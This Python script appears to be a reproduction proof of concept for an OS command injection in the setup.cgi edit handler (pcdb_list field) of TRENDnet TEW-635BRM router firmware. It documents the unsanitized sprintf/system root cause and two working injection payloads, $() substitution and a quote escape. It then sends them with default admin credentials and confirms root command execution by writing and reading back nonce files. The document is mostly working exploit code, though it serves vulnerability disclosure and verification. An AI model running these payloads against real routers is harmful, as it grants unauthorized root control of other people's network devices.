#!/usr/bin/env python3
"""TEW635BRM-F7a (CVE-TBD) -- TRENDnet TEW-635BRM 1.00.1C setup.cgi `edit`
pc_dba.htm branch: pcdb_list OS command injection (CWE-78).

Root cause (setup.cgi edit action @ 0x409ac0):

    char cmd[504];
    sprintf(cmd, "/bin/echo \\"ruleSelect123= %s \\" >> /tmp/yiyi",
            find_val(req, "pcdb_list"));   // no sanitization
    system(cmd);                           // root, web process context

Because the injected text lands INSIDE the double quotes of the echo
argument, a bare `;` is literal and does NOT start a new command.
Two working primitives (both verified on this firmware/image):
  1. command substitution : Z$(/bin/echo <nonce> >/usr/www/<proof>.txt)
  2. quote escape         : x";/bin/echo <nonce> >/usr/www/<proof>.txt;"

EVIDENCE
--------
Each vector writes a random-nonce file into the web root with a root shell
command; the PoC reads the nonce back over HTTP (GET /<proof>.txt).  The
nonce did not exist on the device before, so its content proves the
injected command executed as root.  Controls:
  * benign pcdb_list=0 -> HTTP 200, no proof file;
  * `;` alone (pcdb_list=x;/bin/echo <nonce> >... ) -> HTTP 200 but the
    proof file is absent (semicolon is literal inside the quotes).
The proof files are left in /usr/www (harmless, random names).
"""
import argparse
import base64
import http.client
import os
import re
import sys
import time
import urllib.parse

USER, PASS = "admin", "password"


def get(host, port, path, timeout=15):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request("GET", path, headers={"Authorization": hdr})
        r = c.getresponse()
        d = r.read()
        st = r.status
        c.close()
        return st, d
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def post(host, port, form, timeout=30):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    body = urllib.parse.urlencode(form).encode()
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request("POST", "/setup.cgi", body=body, headers={
            "Authorization": hdr,
            "Content-Type": "application/x-www-form-urlencoded"})
        r = c.getresponse()
        d = r.read()
        st = r.status
        c.close()
        return st, d
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def try_read(host, port, path):
    for _ in range(4):
        st, body = get(host, port, path)
        if st in (200, 404):
            return st, body
        time.sleep(1)
    return st, body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (setup.cgi)")
    a = ap.parse_args()
    m = re.match(r"^http://([^/:]+):(\d+)$", a.target.rstrip("/"))
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    host, port = m.group(1), int(m.group(2))

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:90], bool(holds)))
        if not holds:
            ok = False

    # -- setup ----------------------------------------------------------------
    st, body = get(host, port, "/index.htm")
    check("setup", "authenticated GET /index.htm", "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and len(body) > 300)

    # -- control 1: benign pcdb_list=0 creates no file ------------------------
    n_nonce = os.urandom(6).hex()
    n_proof = "/f7ctl_%s.txt" % n_nonce
    st, _ = try_read(host, port, n_proof)
    check("control", "control proof file absent before", "HTTP %d" % st, st == 404)
    st, body = post(host, port, {"todo": "edit", "this_file": "pc_dba.htm",
                                 "pcdb_list": "0"})
    check("control", "benign pcdb_list=0 edit answered", "HTTP %d" % st, st == 200)
    st, _ = try_read(host, port, n_proof)
    check("control", "benign pcdb_list creates no proof file", "HTTP %d" % st, st == 404)

    # -- control 2: bare ';' does NOT inject (inside double quotes) -----------
    semi_nonce = os.urandom(6).hex()
    semi_proof = "/f7semi_%s.txt" % semi_nonce
    semi_payload = "x;/bin/echo %s >/usr/www%s" % (semi_nonce, semi_proof)
    st, _ = post(host, port, {"todo": "edit", "this_file": "pc_dba.htm",
                              "pcdb_list": semi_payload})
    st2, _ = try_read(host, port, semi_proof)
    check("control", "bare ';' payload is literal inside quotes (no file)",
          "edit HTTP %d, GET proof HTTP %d" % (st, st2), st == 200 and st2 == 404)

    # -- exploit 1: command substitution $() ----------------------------------
    sub_nonce = os.urandom(6).hex()
    sub_proof = "/f7sub_%s.txt" % sub_nonce
    sub_payload = "Z$(/bin/echo %s >/usr/www%s)" % (sub_nonce, sub_proof)
    st, _ = post(host, port, {"todo": "edit", "this_file": "pc_dba.htm",
                              "pcdb_list": sub_payload})
    st2, got = try_read(host, port, sub_proof)
    check("exploit", "$() command substitution ran as root: nonce read back",
          "edit HTTP %d, GET proof HTTP %d body=%r" % (st, st2, got[:32]),
          st == 200 and st2 == 200 and got.strip() == sub_nonce.encode())

    # -- exploit 2: quote escape ";" ------------------------------------------
    quo_nonce = os.urandom(6).hex()
    quo_proof = "/f7quo_%s.txt" % quo_nonce
    quo_payload = 'x";/bin/echo %s >/usr/www%s;"' % (quo_nonce, quo_proof)
    st, _ = post(host, port, {"todo": "edit", "this_file": "pc_dba.htm",
                              "pcdb_list": quo_payload})
    st2, got = try_read(host, port, quo_proof)
    check("exploit", "quote escape \"...\" ran as root: nonce read back",
          "edit HTTP %d, GET proof HTTP %d body=%r" % (st, st2, got[:32]),
          st == 200 and st2 == 200 and got.strip() == quo_nonce.encode())

    # -- after ----------------------------------------------------------------
    st, body = get(host, port, "/index.htm")
    check("after", "web server still serving", "HTTP %d" % st, st == 200)

    print("%-8s %-62s %-90s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 176)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-90s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()
    if ok:
        print("REPRO_VERDICT: PASS setup.cgi edit pcdb_list command injection: "
              "$() nonce %s and quote-escape nonce %s executed as root and read "
              "back over HTTP; benign and ';' controls negative"
              % (sub_nonce, quo_nonce))
        return 0
    print("REPRO_VERDICT: FAIL injection not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
